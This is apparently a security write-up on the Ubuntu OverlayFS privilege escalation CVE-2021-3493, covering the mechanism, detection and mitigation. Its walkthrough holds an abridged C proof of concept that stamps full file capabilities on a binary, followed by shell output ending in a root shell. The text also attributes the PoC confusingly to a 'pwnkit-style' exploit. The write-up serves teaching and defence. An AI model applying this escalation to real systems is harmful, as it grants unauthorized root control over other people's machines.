# overlayfs privilege escalation (CVE-2021-3493)

> The original Ubuntu OverlayFS LPE: because Ubuntu lets unprivileged users mount overlay in a user namespace, setting `security.capability` on an overlay file passes the capability check against the namespace's `s_user_ns` and is then written straight to the underlying file, granting init-namespace capabilities the user never had.

## Mechanism

!!! note "Why it works"
    CVE-2021-3493 is the ancestor of the later overlay capability bugs and the
    reason GameOver(lay) was even reachable. It depends on two Ubuntu-specific
    facts:

    1. **Ubuntu added `FS_USERNS_MOUNT` to overlayfs.** Upstream Linux refuses to
       let an unprivileged user mount OverlayFS inside a user namespace; Ubuntu
       changed that, so an unprivileged user can `unshare -rUm` and mount an
       overlay where they hold all (namespace-local) capabilities.

    2. **Capability validation happened only on the first xattr write.** Setting
       `security.capability` on an overlay file calls `vfs_setxattr`, which runs
       `cap_convert_nscap`. That function checks
       `ns_capable(inode->i_sb->s_user_ns, CAP_SETFCAP)`. For the overlay inode,
       `s_user_ns` is the *new, unprivileged* user namespace — in which the
       caller has `CAP_SETFCAP` — so the check **passes**. OverlayFS then
       performs a *second* `vfs_setxattr` to push the xattr down onto the real
       underlying file (e.g. on ext4). At the time of the bug, that second write
       did **not** re-validate the capability against the underlying filesystem's
       init user namespace, so the capability blob landed on a host-side file as
       if root had set it.

    The escalation is then trivial: write a `security.capability` value granting,
    say, full capabilities (or `cap_setuid`) onto a binary, then execute it
    outside the namespace. Since the underlying file genuinely carries the
    capability in the init namespace, the binary gains those capabilities on
    `exec` and can `setuid(0)`.

    The upstream fix moved capability re-validation *into* `vfs_setxattr`
    itself, so the second (underlying) write is checked against the real
    superblock's user namespace, where the unprivileged caller lacks
    `CAP_SETFCAP`, and the write is rejected. GameOver(lay) (CVE-2023-2640 /
    CVE-2023-32629) later resurfaced because Ubuntu's private
    `__vfs_setxattr_noperm` copy-up path never inherited this hardening.

## Walkthrough

1. Confirm an affected Ubuntu (kernel earlier than the patched release, roughly
   `< 5.11` upstream-equivalent) with unprivileged user namespaces enabled:

```console
$ lsb_release -d
Description:    Ubuntu 20.04.1 LTS
$ uname -r
5.8.0-43-generic
$ sysctl kernel.unprivileged_userns_clone
kernel.unprivileged_userns_clone = 1
```

2. The published PoC (e.g. inspiringz / blasty `pwnkit`-style C) does, in
   essence:

```c
/* create new user + mount namespaces; map current uid -> 0 inside */
unshare(CLONE_NEWNS | CLONE_NEWUSER);
write_uid_gid_maps();

/* mount overlay in the namespace */
mount("overlay", "/tmp/merged", "overlay", 0,
      "lowerdir=/tmp/lower,upperdir=/tmp/upper,workdir=/tmp/work");

/* drop a copy of ourselves into the merged dir */
copyfile("/proc/self/exe", "/tmp/merged/magic", 0777);

/* the magic capability blob: VFS_CAP_REVISION_2 with all caps set */
char cap[] = "\x01\x00\x00\x02\xff\xff\xff\xff\x00\x00\x00\x00"
             "\xff\xff\xff\xff\x00\x00\x00\x00";
setxattr("/tmp/merged/magic", "security.capability",
         cap, sizeof(cap) - 1, 0);
```

3. The `setxattr` passes the `cap_convert_nscap` check (overlay inode's
   `s_user_ns` is the unprivileged ns) and is written down to the upper file on
   the host filesystem. Outside the namespace the upper file now carries full
   file capabilities:

```console
$ getcap /tmp/upper/magic
/tmp/upper/magic = cap_chown,cap_dac_override,...+ep
```

4. Re-exec the now-capable binary; with capabilities in the init namespace it
   raises privileges and spawns a root shell:

```console
$ /tmp/upper/magic shell
# id
uid=0(root) gid=0(root) groups=0(root)
```

!!! warning "Affected versions"
    Ubuntu-specific (depends on Ubuntu's `FS_USERNS_MOUNT` change). Affected
    releases include Ubuntu 20.10, 20.04 LTS, 19.04, 18.04 LTS, 16.04 LTS and
    14.04 ESM with kernels prior to the fixed updates (broadly pre-`5.11`-class
    Ubuntu kernels). Listed in the CISA Known Exploited Vulnerabilities catalog.

## Detection

- Unprivileged `unshare` into user+mount namespace, followed by an overlay
  `mount` and a `setxattr` of `security.capability`.
- Files acquiring file capabilities in user-writable directories
  (overlay `upperdir`s).
- Execution of a freshly capability-stamped binary by a non-root user that then
  calls `setuid(0)`.

## Mitigation

- Update to the patched Ubuntu kernel (the fix relocates capability validation
  into `vfs_setxattr` so the underlying write is re-checked).
- Disable unprivileged user namespaces:
  `sysctl -w kernel.unprivileged_userns_clone=0`.
- Apply AppArmor/seccomp profiles that deny `mount` and unprivileged
  `unshare(CLONE_NEWUSER)` for untrusted workloads.

## References

- [CVE-2021-3493 Ubuntu overlayfs privilege escalation vulnerability analysis — terenceli](http://terenceli.github.io/%E6%8A%80%E6%9C%AF/2022/09/12/CVE-2021-3493-ubuntu-overlayfs-escalation)
- [Ubuntu OverlayFS Local Privesc Vulnerability — Safe Security](https://safe.security/resources/reports-research/ubuntu-overlayfs-vulnerability/)
- [inspiringz/CVE-2021-3493 PoC](https://github.com/inspiringz/CVE-2021-3493)
